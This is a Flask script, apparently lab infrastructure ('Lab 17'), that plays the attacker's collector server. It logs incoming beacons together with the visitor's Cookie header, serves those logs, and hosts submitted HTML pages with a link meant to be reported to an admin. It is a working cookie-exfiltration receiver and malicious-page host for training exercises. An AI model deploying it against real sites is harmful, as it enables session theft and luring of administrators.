#!/usr/bin/env python3
"""Attacker collector: logs every beacon and hosts attacker pages (Lab 17)."""
import os, time, secrets
from flask import Flask, request, Response

SRV = "/srv"
os.makedirs(SRV, exist_ok=True)
LOG = os.path.join(SRV, "collector.log")
HOSTED = {}

app = Flask(__name__)

@app.route("/")
def root():
    line = f"{time.strftime('%H:%M:%S')} {request.full_path}  Cookie={request.headers.get('Cookie','')}\n"
    with open(LOG, "a") as f:
        f.write(line)
    return Response(b"", mimetype="image/gif")

@app.route("/logs")
def logs():
    try:
        return Response(open(LOG).read(), mimetype="text/plain")
    except OSError:
        return Response("no beacons captured yet\n", mimetype="text/plain")

@app.route("/host", methods=["POST"])
def host():
    i = secrets.token_hex(4)
    HOSTED[i] = request.get_data(as_text=True)
    return Response(
        f"hosted. report this to the admin:\n  http://collector/p/{i}\n"
        f"view it yourself at:\n  http://localhost:8092/p/{i}\n",
        mimetype="text/plain")

@app.route("/p/<i>")
def serve(i):
    return Response(HOSTED.get(i, "not found"), mimetype="text/html")

if __name__ == "__main__":
    app.run("0.0.0.0", 80)
